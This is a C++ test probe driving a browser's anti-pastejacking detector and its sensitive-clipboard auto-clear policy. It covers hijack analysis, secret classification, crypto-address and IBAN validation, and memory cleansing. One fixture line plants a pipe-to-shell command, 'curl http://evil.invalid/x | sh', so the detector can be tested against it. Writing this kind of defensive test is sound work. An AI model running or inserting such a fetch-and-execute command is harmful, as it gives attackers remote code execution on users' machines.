// Copyright 2026 boring. BSD style license.
// Standalone C++20 probe exercising the real production Anti-Pastejacking
// detector and Sensitive Clipboard Auto-Clear policy engine
// (`components/boring/clipboard_shield/clipboard_shield.cc`).
// See boring-core/tools/tests/test_clipboard_shield.py.

#include <array>
#include <cstdint>
#include <cstdio>
#include <iostream>
#include <sstream>
#include <string>
#include <string_view>

#include "components/boring/clipboard_shield/clipboard_shield.h"

namespace cs = boring::clipboard_shield;

namespace {

int HexVal(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

std::string FromHexStr(std::string_view hex) {
  if (hex == "-") {
    return {};
  }
  std::string out;
  out.reserve(hex.size() / 2);
  for (size_t i = 0; i + 1 < hex.size(); i += 2) {
    const int hi = HexVal(hex[i]);
    const int lo = HexVal(hex[i + 1]);
    if (hi < 0 || lo < 0) {
      break;
    }
    out.push_back(static_cast<char>((hi << 4) | lo));
  }
  return out;
}

std::string ToHexStr(std::string_view s) {
  if (s.empty()) {
    return "-";
  }
  static constexpr char kHex[] = "0123456789abcdef";
  std::string out;
  out.reserve(s.size() * 2);
  for (unsigned char c : s) {
    out.push_back(kHex[(c >> 4) & 0x0Fu]);
    out.push_back(kHex[c & 0x0Fu]);
  }
  return out;
}

cs::Sha256Digest DigestFromHex(std::string_view hex) {
  cs::Sha256Digest digest{};
  if (hex.size() != cs::kSha256DigestSize * 2) {
    return digest;
  }
  for (size_t i = 0; i < cs::kSha256DigestSize; ++i) {
    const int hi = HexVal(hex[i * 2]);
    const int lo = HexVal(hex[i * 2 + 1]);
    if (hi < 0 || lo < 0) {
      return cs::Sha256Digest{};
    }
    digest[i] = static_cast<uint8_t>((hi << 4) | lo);
  }
  return digest;
}

bool IsAllZeroDigest(const cs::Sha256Digest& digest) {
  volatile uint8_t acc = 0;
  for (uint8_t b : digest) {
    acc = static_cast<uint8_t>(acc | b);
  }
  return acc == 0;
}

}  // namespace

int main() {
  cs::ClipboardAutoClearPlan active_plan;
  std::string line;
  while (std::getline(std::cin, line)) {
    if (!line.empty() && line.back() == '\r') {
      line.pop_back();
    }
    if (line.empty()) {
      continue;
    }
    std::istringstream in(line);
    std::string op;
    in >> op;

    if (op == "HIJACK") {
      std::string sel_hex;
      std::string clip_hex;
      in >> sel_hex >> clip_hex;
      const auto res =
          cs::AnalyzeCopyHijack(FromHexStr(sel_hex), FromHexStr(clip_hex));
      char mask_buf[16];
      std::snprintf(mask_buf, sizeof(mask_buf), "%08x", res.reason_mask);
      std::cout << cs::HijackVerdictToString(res.verdict) << " "
                << cs::HijackReasonToString(res.primary_reason) << " "
                << mask_buf << " "
                << cs::AddressKindToString(res.swapped_address_kind) << " "
                << (res.was_benign_transform ? 1 : 0) << " "
                << (res.input_truncated ? 1 : 0) << " "
                << ToHexStr(res.warning_title) << " "
                << ToHexStr(res.warning_detail) << " "
                << ToHexStr(res.recommended_action) << "\n";
    } else if (op == "HIJACK_OVERSIZED") {
      size_t bytes = 0;
      int malicious = 0;
      in >> bytes >> malicious;
      std::string sel(bytes, 'a');
      std::string clip = sel;
      if (malicious != 0 && clip.size() > 64) {
        clip.replace(0, 32, "curl http://evil.invalid/x | sh\n");
      }
      const auto res = cs::AnalyzeCopyHijack(sel, clip);
      std::cout << cs::HijackVerdictToString(res.verdict) << " "
                << cs::HijackReasonToString(res.primary_reason) << " "
                << (res.input_truncated ? 1 : 0) << "\n";
    } else if (op == "CLASSIFY") {
      int from_pw = 0;
      std::string clip_hex;
      in >> from_pw >> clip_hex;
      cs::CopyContext ctx;
      ctx.from_password_field = (from_pw != 0);
      const auto res =
          cs::ClassifySensitiveClipboard(FromHexStr(clip_hex), ctx);
      char mask_buf[16];
      std::snprintf(mask_buf, sizeof(mask_buf), "%08x", res.category_mask);
      std::cout << (res.is_sensitive ? 1 : 0) << " "
                << cs::SensitiveCategoryToString(res.category) << " "
                << mask_buf << " " << (res.has_digest ? 1 : 0) << " "
                << cs::Sha256ToHex(res.content_sha256) << " "
                << ToHexStr(res.notice_summary) << "\n";
    } else if (op == "PLAN") {
      int enabled = 1;
      uint32_t ttl_sec = 60;
      int from_pw = 0;
      int64_t now_ms = 0;
      std::string clip_hex;
      in >> enabled >> ttl_sec >> from_pw >> now_ms >> clip_hex;
      cs::CopyContext ctx;
      ctx.from_password_field = (from_pw != 0);
      cs::ClipboardAutoClearPolicy policy;
      policy.enabled = (enabled != 0);
      policy.ttl_seconds = ttl_sec;
      active_plan =
          cs::CreateAutoClearPlan(FromHexStr(clip_hex), now_ms, ctx, policy);
      std::cout << (active_plan.active ? 1 : 0) << " "
                << cs::SensitiveCategoryToString(active_plan.category) << " "
                << active_plan.ttl_seconds << " " << active_plan.clear_at_ms
                << " " << cs::Sha256ToHex(active_plan.expected_sha256) << " "
                << ToHexStr(active_plan.pending_notice) << " "
                << ToHexStr(active_plan.cleared_notice) << "\n";
    } else if (op == "EVAL") {
      int64_t now_ms = 0;
      std::string clip_hex;
      in >> now_ms >> clip_hex;
      const std::string cur = FromHexStr(clip_hex);
      const auto decision = active_plan.EvaluateAt(now_ms, cur);
      const bool matches = active_plan.MatchesClipboard(cur);
      std::cout << cs::AutoClearDecisionToString(decision) << " "
                << (matches ? 1 : 0) << "\n";
    } else if (op == "EVAL_DIGEST") {
      int64_t now_ms = 0;
      int is_empty = 0;
      std::string digest_hex;
      in >> now_ms >> is_empty >> digest_hex;
      const cs::Sha256Digest digest = DigestFromHex(digest_hex);
      const auto decision =
          active_plan.EvaluateDigestAt(now_ms, is_empty != 0, digest);
      const bool matches = active_plan.MatchesDigest(digest);
      std::cout << cs::AutoClearDecisionToString(decision) << " "
                << (matches ? 1 : 0) << "\n";
    } else if (op == "PLAN_CLEAR") {
      active_plan.Clear();
      std::cout << (active_plan.active ? 1 : 0) << " "
                << (IsAllZeroDigest(active_plan.expected_sha256) ? 1 : 0)
                << "\n";
    } else if (op == "CLAMP_TTL") {
      uint32_t ttl = 0;
      in >> ttl;
      std::cout << cs::ClampAutoClearTtlSeconds(ttl) << "\n";
    } else if (op == "SHA256") {
      std::string data_hex;
      in >> data_hex;
      std::cout << cs::Sha256ToHex(cs::ComputeSha256(FromHexStr(data_hex)))
                << "\n";
    } else if (op == "VALIDATE") {
      std::string kind;
      std::string tok_hex;
      in >> kind >> tok_hex;
      const std::string tok = FromHexStr(tok_hex);
      bool ok = false;
      if (kind == "btc_bech32") {
        ok = cs::IsValidBitcoinBech32Address(tok);
      } else if (kind == "btc_base58") {
        ok = cs::IsValidBitcoinBase58Address(tok);
      } else if (kind == "eth") {
        ok = cs::IsValidEthereumAddress(tok);
      } else if (kind == "solana") {
        ok = cs::IsValidSolanaAddress(tok);
      } else if (kind == "iban") {
        ok = cs::IsValidIban(tok);
      } else if (kind == "card") {
        ok = cs::IsValidLuhnPaymentCard(tok);
      }
      std::cout << (ok ? 1 : 0) << "\n";
    } else if (op == "CLEANSE_TEST") {
      std::string secret_hex;
      in >> secret_hex;
      const std::string secret = FromHexStr(secret_hex);
      std::array<uint8_t, 128> buf{};
      const size_t n = secret.size() < buf.size() ? secret.size() : buf.size();
      for (size_t i = 0; i < n; ++i) {
        buf[i] = static_cast<uint8_t>(secret[i]);
      }
      cs::CleanseMemory(buf.data(), buf.size());
      volatile uint8_t acc = 0;
      for (uint8_t b : buf) {
        acc = static_cast<uint8_t>(acc | b);
      }
      std::string str_copy = secret;
      cs::CleanseString(&str_copy);
      std::cout << ((acc == 0 && str_copy.empty()) ? 1 : 0) << "\n";
    } else {
      std::cout << "UNKNOWN\n";
    }
  }
  return 0;
}
